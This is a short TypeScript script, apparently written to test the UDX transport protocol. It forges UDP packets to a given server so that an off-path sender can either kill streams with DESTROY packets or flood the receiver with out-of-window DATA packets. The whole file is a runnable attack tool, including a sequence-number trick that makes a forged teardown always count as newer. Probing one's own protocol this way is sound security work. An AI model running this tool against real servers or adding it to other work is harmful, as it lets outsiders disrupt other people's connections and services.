/**
 * Somebody who does not see the connection sends forged packets of UDX to a server (PLANUNG QU4).
 * The address of the server is known; the number of the stream is a guess, or here given.
 *
 *   stranger.ts destroy|flood <ip:port> <number, or 0 for wrong ones> <packets>
 */
import { randomBytes, randomInt } from "node:crypto";
import { createSocket } from "node:dgram";

const [what, to, number, packets] = process.argv.slice(2);
const [host, port] = to.split(":");
const [DATA, DESTROY] = [0x01, 0x10];
const u = createSocket("udp4");

/** The header of UDX: 0xff, version, type, offset of the data, then little endian numbers. */
function packet(type: number, stream: number, seq: number, data: Buffer): Buffer {
	const b = Buffer.alloc(20);
	b.set([0xff, 1, type, 0]);
	b.writeUInt32LE(stream, 4);
	b.writeUInt32LE(4 << 20, 8);
	b.writeUInt32LE(seq >>> 0, 12);
	return Buffer.concat([b, data]);
}
const send = (b: Buffer) => new Promise<void>((r) => u.send(b, Number(port), host, () => r()));

const data = randomBytes(1200);
const start = randomInt(2 ** 32);
for (let i = 0; i < Number(packets); i++) {
	const stream = Number(number) || randomInt(2 ** 32);
	// one of two sequence numbers half the range apart is always "newer", so nothing has to be guessed
	if (what === "destroy") await send(packet(DESTROY, stream, start + (i % 2) * 2 ** 31, Buffer.alloc(0)));
	// data far ahead of what has arrived: the receiver may only keep it and wait
	else await send(packet(DATA, stream, 10 + i, data));
}
u.close();
